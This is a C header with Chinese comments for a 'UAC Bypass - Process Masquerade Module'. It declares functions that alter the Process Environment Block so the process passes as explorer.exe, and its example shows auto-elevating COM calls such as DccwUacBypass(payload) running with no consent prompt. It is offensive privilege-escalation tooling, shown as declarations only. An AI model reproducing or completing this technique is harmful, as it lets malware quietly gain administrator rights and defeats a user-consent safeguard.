/*******************************************************************************
*
*  UAC Bypass - Process Masquerade Module
*  进程伪装模块
*
*  描述：
*  提供进程伪装功能，将当前进程伪装为 explorer.exe
*  这是 UAC 绕过的关键技术，可被多个绕过方法复用
*
*  原理：
*  Windows UAC 检查调用者是否在受信任进程列表中（如 explorer.exe）
*  通过修改 PEB (Process Environment Block)，欺骗 Windows 认为
*  调用者是受信任的进程，从而自动提升权限而不弹出 UAC
*
*******************************************************************************/
#pragma once

#include <Windows.h>


/*
* MasqueradeAsExplorer
*
* 功能：将当前进程伪装为 explorer.exe
*
* 参数：无
*
* 返回值：
*   TRUE  - 伪装成功
*   FALSE - 伪装失败
*
* 说明：
*   此函数修改 PEB 中的进程信息，使 Windows 认为当前进程是 explorer.exe
*   必须在调用任何需要自动提升的 COM 对象之前调用
*
* 示例：
*   if (MasqueradeAsExplorer()) {
*       // 现在可以调用 COM 对象，不会弹出 UAC
*       DccwUacBypass(payload);
*       
*       // 使用完毕后恢复
*       RestoreProcessIdentity();
*   }
*/
BOOL MasqueradeAsExplorer(VOID);

/*
* RestoreProcessIdentity
*
* 功能：恢复进程的真实身份
*
* 参数：无
*
* 返回值：
*   TRUE  - 恢复成功
*   FALSE - 恢复失败
*
* 说明：
*   此函数恢复 PEB 中的原始进程信息
*   建议在 UAC 绕过操作完成后调用，虽然不是必需的
*/
BOOL RestoreProcessIdentity(VOID);

/*
* IsMasqueradeActive
*
* 功能：检查进程伪装是否处于活动状态
*
* 参数：无
*
* 返回值：
*   TRUE  - 进程当前处于伪装状态
*   FALSE - 进程处于正常状态
*/
BOOL IsMasqueradeActive(VOID);



